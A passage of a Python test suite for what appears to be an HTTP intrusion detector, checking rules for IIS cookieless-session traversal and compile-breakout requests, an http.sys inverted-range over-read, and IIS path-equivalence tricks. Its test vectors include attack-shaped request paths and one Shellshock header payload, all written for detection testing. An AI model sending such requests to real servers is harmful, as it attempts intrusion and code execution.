    return [f for f in st.feed([hw.H2Frame(len(blk), hw.FRAME_HEADERS,
                                           hw.FLAG_END_HEADERS, 1, blk)],
                               from_client=True, now=1.0)
            if f.code == "HTTP-023"]


def test_y1_positives():
    for name, (target, sev, breakout) in Y1_POSITIVES.items():
        got = _y1_fire(target)
        check(f"Y1 {name}: HTTP-023 fires", [f.code for f in got]
              == ["HTTP-023"])
        if not got:
            continue
        f = got[0]
        check(f"Y1 {name}: severity {sev}", f.severity == sev)
        check(f"Y1 {name}: exact confidence", f.confidence == hw.EXACT)
        check(f"Y1 {name}: carries CVE-2026-142748",
              tuple(f.cves) == ("CVE-2026-142748",))
        check(f"Y1 {name}: records the token and the dots segment",
              f.evidence["cookieless_token"].startswith("(S(")
              and f.evidence["multidot_segment"] == "...")
        check(f"Y1 {name}: token groups come from the grammar",
              f.evidence["token_groups"] == ["S"])
        check(f"Y1 {name}: breakout code points {breakout}",
              ("breakout_codepoints" in f.evidence) == breakout)
        check(f"Y1 {name}: stage names the right half",
              f.evidence["stage"]
              == ("compile_breakout" if breakout else "traversal"))
        check(f"Y1 {name}: peer recorded",
              f.evidence.get("server_port") == 80)
    # the exact code points, as the oracle defines them
    check("Y1: U+2028 is reported by code point",
          _y1_fire(Y1_POSITIVES["POS1"][0])[0]
          .evidence["breakout_codepoints"] == ["U+2028"])
    check("Y1: U+FF02 is reported by code point",
          _y1_fire(Y1_POSITIVES["POS2"][0])[0]
          .evidence["breakout_codepoints"] == ["U+FF02"])
    # every non-ASCII member of the ported sets reaches Critical
    for ch, label in (("“", "U+201C"), ("”", "U+201D"),
                      ("＂", "U+FF02"), ("\u0085", "U+0085"),
                      (" ", "U+2028"), (" ", "U+2029")):
        tgt = (_Y_TOK + "/x/.../p").encode() + ch.encode("utf-8")
        got = hw.check_nemesiis(_y1_msg(tgt))
        check(f"Y1: {label} is a breakout character",
              got and got[0].severity == "critical"
              and got[0].evidence["breakout_codepoints"] == [label])
    # ASCII quote, CR and LF are NOT used: they never reach the compile step
    for raw, label in ((b'"', "ascii quote"), (b"\r", "CR"), (b"\n", "LF")):
        tgt = (_Y_TOK + "/x/.../p").encode() + raw
        got = hw.check_nemesiis(_y1_msg(tgt))
        check(f"Y1: {label} alone leaves it at High, not Critical",
              got and got[0].severity == "high")
    check("Y1: the dynamic-compile annotation never gates",
          _y1_fire(_Y_TOK + "/x/.../p")[0].severity == "high")
    for ext in ("aspx", "asmx", "ashx", "asax"):
        got = _y1_fire(_Y_TOK + f"/x/.../p.{ext}")
        check(f"Y1: .{ext} earns the dynamic-compile annotation",
              got and got[0].evidence.get("dynamic_compile_target") == ext)
    got = _y1_fire(_Y_TOK + "/x/.../p.txt")
    check("Y1: an unlisted extension still fires, with no annotation",
          got and "dynamic_compile_target" not in got[0].evidence)


def test_y1_negatives():
    for name, target in Y1_NEGATIVES.items():
        check(f"Y1 {name}: must not fire", not _y1_fire(target))
    # each ingredient alone is silent, which is the whole zero-FP argument
    check("Y1: (A) alone - curly quotes in a query are ordinary text",
          not _y1_fire("/search?q=%E2%80%9Cpasted%E2%80%9D"))
    check("Y1: (B) alone - a real cookieless session",
          not _y1_fire("/(S(abcdefghijklmnopqrstuvwx))/default.aspx"))
    check("Y1: (C) alone - a dots-only segment is scanner noise",
          not _y1_fire("/x/.../y"))
    check("Y1: (A) and (C) without the token stay silent",
          not _y1_fire("/x/.../%E2%80%A8p"))
    check("Y1: (A) and (B) without the dots stay silent",
          not _y1_fire(_Y_TOK + "/x/%E2%80%A8p"))
    # two dots is an ordinary parent reference, at any depth
    for t in ("/x/../y", "/../y", "/x/..", _Y_TOK + "/../y"):
        check(f"Y1: two dots is not a breakout ({t})", not _y1_fire(t))
    # the fullwidth dot is not a dot
    check("Y1: three fullwidth dots are not a dots-only segment",
          not _y1_fire("/(S(aaaa))/x/．．．/p"))
    # (C) is "a segment consisting ONLY of dots". A segment that merely
    # CONTAINS a dot run is an ordinary file name and must not count.
    for seg in ("a...b", "....x", "x...", "...x", "a.b.c...d", "v1...2"):
        check(f"Y1: a segment containing dots is not dots-only ({seg})",
              not _y1_fire(f"/(S(aaaa))/x/{seg}/%E2%80%A8p"))
    check("Y1: and the dots-only form still fires alongside one",
          bool(_y1_fire("/(S(aaaa))/a...b/.../%E2%80%A8p")))
    # a response is never a request
    m = hw.ParsedMessage(kind="response")
    m.status = 200
    m.target = (_Y_TOK + "/x/.../%E2%80%A8p").encode()
    check("Y1: a response carrying the target fires nothing",
          not hw.check_nemesiis(m))
    check("Y1: no target at all is silent", not hw.check_nemesiis(
        hw.ParsedMessage(kind="request")))
    # The decoded target is capped: past the traversal it carries the
    # injected VB source, which must never be logged in full.
    long_tail = "p" * 4000
    got = _y1_fire(_Y_TOK + "/x/.../%E2%80%A8" + long_tail)
    check("Y1: the decoded target is logged to 256 bytes and no further",
          got and len(got[0].evidence["decoded_target"]) == 256)
    check("Y1: and no other evidence field carries the tail",
          got and not any(long_tail[:300] in str(v)
                          for v in got[0].evidence.values()))


def test_y1_dots_depth_and_carriers():
    # four or more dots also count
    for dots in ("...", "....", "........"):
        check(f"Y1: {len(dots)} dots counts",
              bool(_y1_fire(_Y_TOK + f"/x/{dots}/%E2%80%A8p")))
    # the token may sit at any depth, and so may the dots
    check("Y1: token under a virtual directory",
          bool(_y1_fire("/app/(S(aaaa))/x/.../%E2%80%A8p")))
    check("Y1: dots before the token",
          bool(_y1_fire("/.../(S(aaaa))/x/%E2%80%A8p")))
    # backslash folds to '/' for splitting
    check("Y1: a backslash separates segments",
          bool(_y1_fire(_Y_TOK + "\\x\\...\\%E2%80%A8p")))
    # %uNNNN is accepted as a superset
    check("Y1: %u2028 reaches the breakout set",
          bool(_y1_fire(_Y_TOK + "/x/.../%u2028p")))
    check("Y1: %u002E dots are decoded to real dots",
          bool(_y1_fire(_Y_TOK + "/x/%u002E%u002E%u002E/%E2%80%A8p")))
    # decoding runs ONCE
    check("Y1: a doubly-encoded dot run is not a dots-only segment",
          not _y1_fire(_Y_TOK + "/x/%252E%252E%252E/%E2%80%A8p"))
    # the fragment is not a carrier
    check("Y1: the fragment is not a carrier",
          not _y1_fire(_Y_TOK + "/x#/.../%E2%80%A8p"))
    # query-side carriers, each separator
    for sep in ("?p=", "&p=", ";p="):
        check(f"Y1: a dots segment after '{sep}' is a carrier",
              bool(_y1_fire(_Y_TOK + "/x" + sep + ".../%E2%80%A8p")))


def test_y1_h2c():
    for name, (target, sev, _b) in Y1_POSITIVES.items():
        got = _y1_h2(target)
        check(f"Y1 {name} over h2c: fires at {sev}",
              [f.code for f in got] == ["HTTP-023"]
              and got[0].severity == sev)
    for name, target in Y1_NEGATIVES.items():
        check(f"Y1 {name} over h2c: silent", not _y1_h2(target))


def test_y1_cookieless_grammar():
    """The ported CookielessHelper.IsValidHeader, at its own boundaries."""
    V = hw.cookieless_is_valid_header
    for inner, want in (
            (b"S(a)", True), (b"X()", True), (b"S(abc)", True),
            (b"S(abc)D(ef)", True), (b"S(a)D(b)E(c)", True),
            (b"", False), (b"S(", False), (b"S()x", False),
            (b"s(a)", False),            # must be a CAPITAL letter
            (b"1(a)", False), (b"(a)", False),
            (b"S(a", False),             # no closing paren
            (b"S(a/b)", False),          # no '/' inside
            (b"S(a))", False),           # trailing char not consumed
            (b"S(a)x", False),
            (b"XY", False),              # under the minimum length
            (b"X(", False),
            (b"S(a)D(", False),
    ):
        check(f"IsValidHeader({inner!r}) == {want}", V(inner) == want)
    # the whole-segment form the rule actually looks for
    D = hw.iis_decode_target
    S = hw.iis_cookieless_segment
    check("token: a bare (S(a)) segment is found",
          S(D(b"/(S(a))/x")) == b"(S(a))")
    check("token: multiple groups are found",
          S(D(b"/(S(abc)D(ef))/x")) == b"(S(abc)D(ef))")
    check("token: a segment without the outer parens is not a token",
          S(D(b"/S(a)/x")) is None)
    check("token: an empty-parens segment is not a token",
          S(D(b"/()/x")) is None)
    check("token groups: the identifier letters, in order",
          hw.cookieless_token_groups(b"S(abc)D(ef)") == ["S", "D"])


def test_y1_vb_predicates():
    """The ported Roslyn predicates, including the ASCII members."""
    for ch in '"“”＂':
        check(f"IsDoubleQuote(U+{ord(ch):04X})", hw.vb_is_double_quote(ch))
    for ch in "\r\n\u0085  ":
        check(f"IsNewLine(U+{ord(ch):04X})", hw.vb_is_new_line(ch))
    for ch in "a'‘’ \t":
        check(f"U+{ord(ch):04X} is neither a quote nor a newline",
              not hw.vb_is_double_quote(ch) and not hw.vb_is_new_line(ch))
    check("the rule's set is the non-ASCII members only",
          hw.VB_BREAKOUT_NONASCII
          == frozenset("“”＂\u0085  "))
    check("ASCII quote, CR and LF are excluded from the rule's set",
          not (hw.VB_BREAKOUT_NONASCII & frozenset('"\r\n')))
    check("FULLWIDTH_QUOTATION_MARK is U+FF02, per s_fullwidth",
          "＂" in hw.VB_DOUBLE_QUOTE_NONASCII
          and ord("＂") == 0xFF00 - 0x0020 + ord('"'))


# --- HTTP-024 -------------------------------------------------------------
Y2_BOUNDARY = b"3d6b6a416f9b5"


def _y2_part(rng, body=b"X" * 16, extra=b""):
    return (b"--" + Y2_BOUNDARY + b"\r\nContent-Type: text/plain\r\n"
            + extra + b"Content-Range: " + rng + b"\r\n\r\n" + body
            + b"\r\n")


def _y2_h2(status=b"206", ctype=None, cr=None, body=None, req=None,
           peer=("198.51.100.9", "203.0.113.4", 80), watch=None, now=100.0):
    st = hw.H2ConnectionState("y2", synced=True, peer=peer,
                              shortname_watch=watch)
    out = []
    if req is not None:
        blk = b"".join(_hpack_literal(n, v) for n, v in req)
        out += st.feed([hw.H2Frame(len(blk), hw.FRAME_HEADERS,
                                   hw.FLAG_END_HEADERS, 1, blk)],
                       from_client=True, now=now)
    hdrs = [(b":status", status)]
    if ctype is not None:
        hdrs.append((b"content-type", ctype))
    if cr is not None:
        hdrs.append((b"content-range", cr))
    blk = b"".join(_hpack_literal(n, v) for n, v in hdrs)
    out += st.feed([hw.H2Frame(len(blk), hw.FRAME_HEADERS,
                               hw.FLAG_END_HEADERS, 1, blk)],
                   from_client=False, now=now)
    if body is not None:
        out += st.feed([hw.H2Frame(len(body), hw.FRAME_DATA, 0, 1, body)],
                       from_client=False, now=now)
    return [f for f in out if f.code == "HTTP-024"]


def test_y2_positives():
    mp = b"multipart/byteranges; boundary=" + Y2_BOUNDARY
    body = (_y2_part(b"bytes 0-499/5000")
            + _y2_part(b"bytes 5000-4998/5000")
            + b"--" + Y2_BOUNDARY + b"--\r\n")
    got = _y2_h2(ctype=mp, body=body,
                 req=[(b":method", b"GET"), (b":path", b"/f.dat"),
                      (b"range", b"bytes=0-499,5000-4998")])
    check("Y2 POS1: one finding, on the offending part only", len(got) == 1)
    if got:
        f = got[0]
        check("Y2 POS1: Critical", f.severity == "critical")
        check("Y2 POS1: carries CVE-2026-145705",
              tuple(f.cves) == ("CVE-2026-145705",))
        check("Y2 POS1: names the part index", f.evidence["part_index"] == 2)
        check("Y2 POS1: records both positions",
              f.evidence["first_pos"] == 5000
              and f.evidence["last_pos"] == 4998)
        check("Y2 POS1: records how far it inverted",
              f.evidence["inverted_by"] == 2)
        check("Y2 POS1: the multi-range request is annotated",
              f.evidence.get("request_ranges") == 2)
        check("Y2 POS1: where it was seen",
              f.evidence["where"] == "multipart_part"
              and f.evidence["transport"] == "h2c")
        check("Y2 POS1: no body byte is logged",
              not any("X" * 8 in str(v) for v in f.evidence.values()))
    got = _y2_h2(cr=b"bytes 10-8/100")
    check("Y2 POS2: a single-range 206 fires from the headers",
          len(got) == 1 and got[0].evidence["where"] == "response_header")
    check("Y2 POS2: Critical with the CVE",
          got and got[0].severity == "critical"
          and tuple(got[0].cves) == ("CVE-2026-145705",))


def test_y2_negatives():
    mp = b"multipart/byteranges; boundary=" + Y2_BOUNDARY
    ok = (_y2_part(b"bytes 0-9/100") + _y2_part(b"bytes 20-29/100")
          + b"--" + Y2_BOUNDARY + b"--\r\n")
    check("Y2 NEG1: a well-formed two-part 206 is silent",
          not _y2_h2(ctype=mp, body=ok))
    check("Y2 NEG2: a one-byte range is valid",
          not _y2_h2(cr=b"bytes 0-0/1"))
    check("Y2 NEG3: a 200 whose BODY mentions Content-Range is silent",
          not _y2_h2(status=b"200", ctype=b"text/plain",
                     body=b"Content-Range: bytes 9-1/10\r\n"))
    check("Y2 NEG4: a 416 unsatisfied range is correct, not a leak",
          not _y2_h2(status=b"416", cr=b"bytes */5000"))
    # a 206 whose body mentions it but which is not multipart: no scanner
    check("Y2: a 206 with no multipart type never scans its body",
          not _y2_h2(ctype=b"application/octet-stream",
                     body=b"Content-Range: bytes 9-1/10\r\n\r\n"))
    # other statuses never scan
    for st in (b"200", b"301", b"404", b"500"):
        check(f"Y2: status {st.decode()} never scans",
              not _y2_h2(status=st, ctype=b"multipart/byteranges; boundary="
                         + Y2_BOUNDARY, body=_y2_part(b"bytes 9-1/10")))
    # a non-bytes unit is not ours to judge
    check("Y2: a non-bytes range unit is ignored",
          not _y2_h2(cr=b"items 9-1/10"))
    check("Y2: an unparsable Content-Range is ignored, not guessed at",
          not _y2_h2(cr=b"bytes nonsense"))
    # The unsatisfied form belongs on a 416, but a server that sends it on a
    # 206 is merely confused, not leaking: there are no positions to invert.
    check("Y2: a 206 carrying the unsatisfied */N form fires nothing",
          not _y2_h2(cr=b"bytes */5000"))
    check("Y2: and it parses with no first-pos or last-pos at all",
          hw.parse_content_range(b"bytes */5000").get("first_pos") is None
          and hw.parse_content_range(b"bytes */5000")["unsatisfied"])
    check("Y2: a Content-Range with no complete-length still judged",
          len(_y2_h2(cr=b"bytes 10-8/*")) == 1)
    check("Y2: and the valid open-ended form is silent",
          not _y2_h2(cr=b"bytes 0-9/*"))


def test_y2_annotations():
    mp = b"multipart/byteranges; boundary=" + Y2_BOUNDARY
    # part_past_eof: the part reaches past the stated representation length
    got = _y2_h2(cr=b"bytes 200-100/50")
    check("Y2: part_past_eof when last-pos is beyond complete-length",
          got and got[0].evidence.get("part_past_eof") is True)
    got = _y2_h2(cr=b"bytes 10-8/100")
    check("Y2: no part_past_eof when the part stays inside",
          got and "part_past_eof" not in got[0].evidence)
    # the multi-range annotation needs two or more ranges
    got = _y2_h2(cr=b"bytes 10-8/100",
                 req=[(b":method", b"GET"), (b":path", b"/f"),
                      (b"range", b"bytes=10-8")])
    check("Y2: a single-range request earns no range annotation",
          got and "request_ranges" not in got[0].evidence)
    got = _y2_h2(cr=b"bytes 10-8/100",
                 req=[(b":method", b"GET"), (b":path", b"/f"),
                      (b"range", b"bytes=0-9,20-29,40-49")])
    check("Y2: three ranges are counted",
          got and got[0].evidence.get("request_ranges") == 3)
    # the short-name annotation, inside and outside its window
    w = hw.ShortNameWatch()
    w.mark("198.51.100.9", 100.0)
    got = _y2_h2(cr=b"bytes 10-8/100", watch=w, now=200.0)
    check("Y2: a recent short-name probe is annotated",
          got and got[0].evidence.get("shortname_probe_recent") is True)
    got = _y2_h2(cr=b"bytes 10-8/100", watch=w, now=100.0 + 601.0)
    check("Y2: past ten minutes the annotation is gone",
          got and "shortname_probe_recent" not in got[0].evidence)
    check("Y2: the short-name window is ten minutes",
          hw.SHORTNAME_WINDOW == 600.0)
    # and it can never fire on its own
    w2 = hw.ShortNameWatch()
    w2.mark("198.51.100.9", 100.0)
    check("Y2: a short-name probe with a correct 206 fires nothing",
          not _y2_h2(cr=b"bytes 0-9/100", watch=w2, now=120.0))
    S = hw.path_has_shortname
    for p, want in ((b"/PROGRA~1/x", True), (b"/progra~1", True),
                    (b"/A~1.TXT", True), (b"/x/VERYLONGNAME~12/y", False),
                    (b"/normal/path", False), (b"/no-tilde/x", False),
                    (b"/~1/x", False), (b"/a~b/x", False),
                    (b"/f.dat?q=A~1", False)):
        check(f"shortname({p!r}) == {want}", S(p) == want)


def test_y2_scanner_bounds():
    """The scanner is bounded and never buffers a body byte."""
    ctx = {"transport": "test"}
    # a boundary split across two DATA frames
    body = _y2_part(b"bytes 9-1/10")
    for cut in (4, 10, len(Y2_BOUNDARY), len(body) // 2, len(body) - 3):
        sc = hw.RangePartScanner(Y2_BOUNDARY, ctx=ctx)
        got = sc.feed(body[:cut]) + sc.feed(body[cut:])
        check(f"scanner: a part split at {cut} is still found",
              len(got) == 1 and got[0].evidence["last_pos"] == 1)
    # byte-at-a-time delivery
    sc = hw.RangePartScanner(Y2_BOUNDARY, ctx=ctx)
    got = []
    for i in range(len(body)):
        got += sc.feed(body[i:i + 1])
    check("scanner: byte-at-a-time delivery still finds the part",
          len(got) == 1)
    # the carry never grows
    sc = hw.RangePartScanner(Y2_BOUNDARY, ctx=ctx)
    for _ in range(50):
        sc.feed(b"Z" * 4096)
    check("scanner: the carry stays under one delimiter",
          len(sc.buf) < len(sc.delim))
    # oversized part headers are abandoned, not buffered
    sc = hw.RangePartScanner(Y2_BOUNDARY, ctx=ctx)
    huge = (b"--" + Y2_BOUNDARY + b"\r\n" + b"X-Pad: " + b"p" * 4096)
    sc.feed(huge)
    check("scanner: headers past the cap are dropped, not accumulated",
          len(sc.buf) <= hw.RANGE_PART_HEADER_CAP)
    check("scanner: and it resumes at the next delimiter",
          len(sc.feed(b"\r\n" + _y2_part(b"bytes 9-1/10"))) == 1)
    # the part cap stops after RANGE_MAX_PARTS
    sc = hw.RangePartScanner(Y2_BOUNDARY, ctx=ctx)
    many = _y2_part(b"bytes 0-9/100") * (hw.RANGE_MAX_PARTS + 10)
    sc.feed(many)
    check("scanner: stops at the part cap",
          sc.done and sc.parts <= hw.RANGE_MAX_PARTS)
    check("scanner: a finished scanner ignores further data",
          not sc.feed(_y2_part(b"bytes 9-1/10")))
    # a part with no Content-Range is simply not judged
    sc = hw.RangePartScanner(Y2_BOUNDARY, ctx=ctx)
    check("scanner: a part without Content-Range is skipped",
          not sc.feed(b"--" + Y2_BOUNDARY
                      + b"\r\nContent-Type: text/plain\r\n\r\nbody\r\n"))
    # a quoted boundary
    check("boundary: quotes are stripped",
          hw.multipart_byteranges_boundary(
              b'multipart/byteranges; boundary="ABC"') == b"ABC")
    check("boundary: a missing boundary gives None",
          hw.multipart_byteranges_boundary(b"multipart/byteranges") is None)
    check("boundary: another multipart type is not ours",
          hw.multipart_byteranges_boundary(
              b"multipart/form-data; boundary=ABC") is None)


def test_y2_http1_no_cve_attribution():
    """The same invariant on HTTP/1.1: same code, no CVE attribution."""
    w = hw.HttpWatch()
    src, dst = "198.51.100.21", "203.0.113.21"
    w.feed("h", src, dst, 80,
           b"GET /f.dat HTTP/1.1\r\nHost: x\r\nRange: bytes=10-8\r\n\r\n",
           True, now=10.0)
    resp = (b"HTTP/1.1 206 Partial Content\r\n"
            b"Content-Range: bytes 10-8/100\r\nContent-Length: 0\r\n\r\n")
    got = [f for f in w.feed("h", src, dst, 80, resp, False, now=11.0)
           if f.code == "HTTP-024"]
    check("Y2 H1: the same code fires", len(got) == 1)
    check("Y2 H1: with NO CVE attribution", got and tuple(got[0].cves) == ())
    check("Y2 H1: and says why in the evidence",
          got and "not the CVE's path" in got[0].evidence["cve_attribution"])
    check("Y2 H1: transport recorded as http1",
          got and got[0].evidence["transport"] == "http1")
    check("Y2 H1: still Critical - the invariant is still broken",
          got and got[0].severity == "critical")
    # multipart over HTTP/1.1 too
    body = _y2_part(b"bytes 9-1/10") + b"--" + Y2_BOUNDARY + b"--\r\n"
    mresp = (b"HTTP/1.1 206 Partial Content\r\nContent-Type: "
             b"multipart/byteranges; boundary=" + Y2_BOUNDARY
             + b"\r\nContent-Length: " + str(len(body)).encode()
             + b"\r\n\r\n" + body)
    w2 = hw.HttpWatch()
    w2.feed("m", src, dst, 80, b"GET /f.dat HTTP/1.1\r\nHost: x\r\n\r\n",
            True, now=10.0)
    got = [f for f in w2.feed("m", src, dst, 80, mresp, False, now=11.0)
           if f.code == "HTTP-024"]
    check("Y2 H1: multipart parts are scanned too",
          len(got) == 1 and tuple(got[0].cves) == ())
    # a correct HTTP/1.1 206 stays silent
    w3 = hw.HttpWatch()
    w3.feed("o", src, dst, 80, b"GET /f.dat HTTP/1.1\r\nHost: x\r\n\r\n",
            True, now=10.0)
    ok = (b"HTTP/1.1 206 Partial Content\r\n"
          b"Content-Range: bytes 0-9/100\r\nContent-Length: 0\r\n\r\n")
    check("Y2 H1: a correct 206 is silent",
          not [f for f in w3.feed("o", src, dst, 80, ok, False, now=11.0)
               if f.code == "HTTP-024"])


def test_y_registry_and_catalog():
    r23 = hw.FINDING_REGISTRY["HTTP-023"]
    r24 = hw.FINDING_REGISTRY["HTTP-024"]
    check("Y1 registry: name, tier B, critical, exact",
          r23.name == "nemesiis_cookieless_compile_breakout"
          and r23.tier == "B" and r23.severity == hw.CRITICAL
          and r23.confidence == hw.EXACT)
    check("Y2 registry: name, tier B, critical, exact",
          r24.name == "httpsys_multirange_overread"
          and r24.tier == "B" and r24.severity == hw.CRITICAL
          and r24.confidence == hw.EXACT)
    check("Y1 is attack-class; Y2 is not - it reports a server's own reply",
          "HTTP-023" in hw.ATTACK_CODES
          and "HTTP-024" not in hw.ATTACK_CODES)
    c = hw.CVE_CATALOG["CVE-2026-142748"]
    check("CVE-2026-142748: 9.8, CWE-94, not KEV",
          c["score"] == 9.8 and c["cwe"] == "CWE-94" and not c["kev"])
    check("CVE-2026-142748: the NVD vector",
          c["vector"] == "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H")
    check("CVE-2026-142748: the note records that MSRC rev 1 understates it",
          "PREDATES" in c["note"])
    c = hw.CVE_CATALOG["CVE-2026-145705"]
    check("CVE-2026-145705: 7.5, CWE-125, not KEV",
          c["score"] == 7.5 and c["cwe"] == "CWE-125" and not c["kev"])
    check("CVE-2026-145705: the note explains Critical over a 7.5 score",
          "not an attempt" in c["note"])
    check("make_finding: an empty cves tuple means no attribution",
          tuple(hw.make_finding("HTTP-024", {}, cves=()).cves) == ())
    check("make_finding: omitting cves keeps the registry's",
          tuple(hw.make_finding("HTTP-024", {}).cves)
          == ("CVE-2026-145705",))


def test_y1_critical_survives_dedup():
    """A NemesIIS attacker probes, then exploits: high, then critical.

    Found in the sealed lab, exactly as the ScreenConnect case was. With a
    shared attack-dedup slot the high traversal finding swallowed the
    critical breakout - the operator would see the probe and not the code
    execution.
    """
    w = hw.HttpWatch()
    src, dst = "198.51.100.77", "203.0.113.77"
    high = _Y_TOK + "/x/.../p.aspx"
    crit = _Y_TOK + "/x/.../%E2%80%A8p"

    def send(target, fid, now):
        raw = (b"GET " + target.encode() + b" HTTP/1.1\r\nHost: iis\r\n"
               b"Content-Length: 0\r\n\r\n")
        return [f for f in w.feed(fid, src, dst, 80, raw, True, now=now)
                if f.code == "HTTP-023"]
    first = send(high, "p1", 1.0)
    check("Y1 dedup: the High traversal fires",
          len(first) == 1 and first[0].severity == "high")
    second = send(crit, "p2", 2.0)
    check("Y1 dedup: the Critical breakout still surfaces",
          len(second) == 1 and second[0].severity == "critical")
    check("Y1 dedup: a repeated High is rate-limited",
          not send(high, "p3", 3.0))
    check("Y1 dedup: a repeated Critical is rate-limited too",
          not send(crit, "p4", 4.0))
    check("Y1 dedup: both split codes are named in one place",
          hw.SEVERITY_SPLIT_CODES
          == frozenset({"HTTP-023", "HTTP-026", "HTTP-129", "HTTP-133"}))
    # the split touches no other code
    w2 = hw.HttpWatch()
    sh = (b"GET / HTTP/1.1\r\nHost: v\r\n"
          b"User-Agent: () { :;}; id\r\n\r\n")
    one = [f for f in w2.feed("s1", src, dst, 80, sh, True, now=1.0)
           if f.code == "HTTP-080"]
    two = [f for f in w2.feed("s2", src, dst, 80, sh, True, now=2.0)
           if f.code == "HTTP-080"]
    check("Y1 dedup: the severity split touches no other code",
          len(one) == 1 and not two)


# ---------------------------------------------------------------------------
# Preflight Y3: IIS path equivalence (HTTP-025, HTTP-026) — CVE-2026-105519
# ---------------------------------------------------------------------------
Y3_POSITIVES = {
    "minimal_core": b"/(S(x))/a/..?",
    "poc_shape": b"/(S(1234567890123456789012))/a/b.js/..?",
    "backslash_dotdot": b"/(S(x))/a\\..?",
    "backslash_token": b"\\(S(x))\\a\\..?",
    "stacked_tokens": b"/(S(x))/(A(y))/a/..?x=1",
    "deep_path": b"/app/(S(abc))/dir/sub/..?q",
    "handler_ashx": b"/(S(x))/a/h.ashx/..?q",
    "second_query": b"/(S(x))/a/..?q=/..?",
    "multi_group_token": b"/(S(a)D(b))/x/..?q",
}
Y3_NEGATIVES = {
    "token_only": b"/(S(x))/default.aspx",
    "real_session": b"/(S(lit3py55t21z5v55vlm25s55))/default.aspx",
    "dotdot_only": b"/a/..?q",
    "dotdot_no_token": b"/a/b/..?x=1",
    "lower_case_token": b"/(s(x))/a/..?",
    "dots_not_last": b"/(S(x))/../a?q",
    "byte_between": b"/(S(x))/a/..x?q",
    "single_dot": b"/(S(x))/a/.?q",
    "triple_dot": b"/(S(x))/a/...?q",
    "no_query": b"/(S(x))/a/..",
    "token_after_dots": b"/a/..?/(S(x))",
    "no_separator": b"/(S(x))/a..?q",
    "empty_token": b"/()/a/..?q",
    "forms_url": b"/(S(x))/login.aspx?ReturnUrl=%2fdefault.aspx",
}
Y3B_POSITIVES = {
    "encoded_query": b"/(S(x))/a/..%3Fq",
    "encoded_query_upper": b"/(S(x))/a/..%3fq",
    "encoded_token": b"/%28S%28x%29%29/a/..?q",
    "encoded_dots": b"/(S(x))/a/%2E%2E?q",
    "encoded_separator": b"/(S(x))/a%2F..?q",
}


def _y3_msg(target):
    m = hw.ParsedMessage(kind="request")
    m.method = b"GET"
    m.target = target
    return m


def _y3_fire(target, peer=("198.51.100.5", "203.0.113.5", 80),
             exchange=None, patheq=None, now=1.0):
    return hw.check_iis_patheq(_y3_msg(target), peer=peer,
                               exchange_watch=exchange,
                               patheq_watch=patheq, now=now)


def _y3_h2(target, peer=("198.51.100.5", "203.0.113.5", 80), exchange=None):
    st = hw.H2ConnectionState("y3h2", synced=True, peer=peer,
                              exchange_watch=exchange)
    blk = b"".join(_hpack_literal(n, v) for n, v in [
        (b":method", b"GET"), (b":path", target), (b":scheme", b"http"),
        (b":authority", b"iis.lab")])
    return [f for f in st.feed([hw.H2Frame(len(blk), hw.FRAME_HEADERS,
                                           hw.FLAG_END_HEADERS, 1, blk)],
                               from_client=True, now=1.0)
            if f.code in ("HTTP-025", "HTTP-026")]


def test_y3_positives():
    for name, target in Y3_POSITIVES.items():
        got = _y3_fire(target)
        check(f"Y3 {name}: HTTP-025 fires",
              [f.code for f in got] == ["HTTP-025"])
        if not got:
            continue
        f = got[0]
        check(f"Y3 {name}: critical", f.severity == hw.CRITICAL)
        check(f"Y3 {name}: exact confidence", f.confidence == hw.EXACT)
        check(f"Y3 {name}: carries CVE-2026-105519",
              tuple(f.cves) == ("CVE-2026-105519",))
        check(f"Y3 {name}: records the token and the separator",
              f.evidence["cookieless_token"].startswith("(")
              and f.evidence["dotdot_separator"] in ("/", "\\"))
        check(f"Y3 {name}: the raw target is recorded, undecoded",
              f.evidence["raw_target"] == target.decode("latin-1"))
        check(f"Y3 {name}: no decoded_target on the literal leg",
              "decoded_target" not in f.evidence)
    # the separator is reported as it appeared
    check("Y3: a backslash separator is reported as one",
          _y3_fire(Y3_POSITIVES["backslash_dotdot"])[0]
          .evidence["dotdot_separator"] == "\\")
    # annotations that never gate
    got = _y3_fire(Y3_POSITIVES["stacked_tokens"])
    check("Y3: stacked tokens are counted, not keyed on",
          got and got[0].evidence.get("stacked_tokens") == 2)
    check("Y3: a single token earns no stacked annotation",
          "stacked_tokens" not in _y3_fire(Y3_POSITIVES["minimal_core"])[0]
          .evidence)
    got = _y3_fire(Y3_POSITIVES["backslash_token"])
    check("Y3: tail_shape records the backslashes",
          got and "backslash_separator" in got[0].evidence["tail_shape"])
    got = _y3_fire(Y3_POSITIVES["second_query"])
    check("Y3: tail_shape records a second query mark",
          got and "second_query_mark" in got[0].evidence["tail_shape"])
    check("Y3: the minimal core has no tail shape at all",
          "tail_shape" not in _y3_fire(Y3_POSITIVES["minimal_core"])[0]
          .evidence)
    check("Y3: token groups come from the reused grammar",
          _y3_fire(Y3_POSITIVES["multi_group_token"])[0]
          .evidence["token_groups"] == ["S", "D"])


def test_y3_negatives():
    for name, target in Y3_NEGATIVES.items():
        check(f"Y3 {name}: must not fire", not _y3_fire(target))
    # each ingredient alone, which is the zero-FP argument
    check("Y3: a token alone is a real cookieless session",
          not _y3_fire(b"/(S(abcdefghijklmnopqrstuvwx))/app/page.aspx"))
    check("Y3: a dot-dot before a query alone is traversal noise",
          not _y3_fire(b"/static/js/..?v=2"))
    # a response is never a request
    m = hw.ParsedMessage(kind="response")
    m.status = 200
    m.target = b"/(S(x))/a/..?q"
    check("Y3: a response carrying the shape fires nothing",
          not hw.check_iis_patheq(m))
    check("Y3: an empty target is silent",
          not hw.check_iis_patheq(_y3_msg(b"")))
    # the dots must be the LAST thing in the path, exactly
    for tail in (b"/..%20?q", b"/.. ?q", b"/..a?q", b"/a..?q", b"/..?",):
        got = _y3_fire(b"/(S(x))/a" + tail)
        want = tail == b"/..?"
        check(f"Y3: tail {tail!r} fires {want}", bool(got) == want)


def test_y3b_encoded():
    for name, target in Y3B_POSITIVES.items():
        got = _y3_fire(target)
        check(f"Y3b {name}: HTTP-026 fires",
              [f.code for f in got] == ["HTTP-026"])
        if not got:
            continue
        f = got[0]
        check(f"Y3b {name}: high without Exchange context",
              f.severity == hw.HIGH)
        check(f"Y3b {name}: carries CVE-2026-105519",
              tuple(f.cves) == ("CVE-2026-105519",))
        check(f"Y3b {name}: both targets recorded",
              f.evidence["raw_target"] == target.decode("latin-1")
              and f.evidence["decoded_target"] != f.evidence["raw_target"])
    # one request never yields both codes
    for target in list(Y3_POSITIVES.values()) + list(Y3B_POSITIVES.values()):
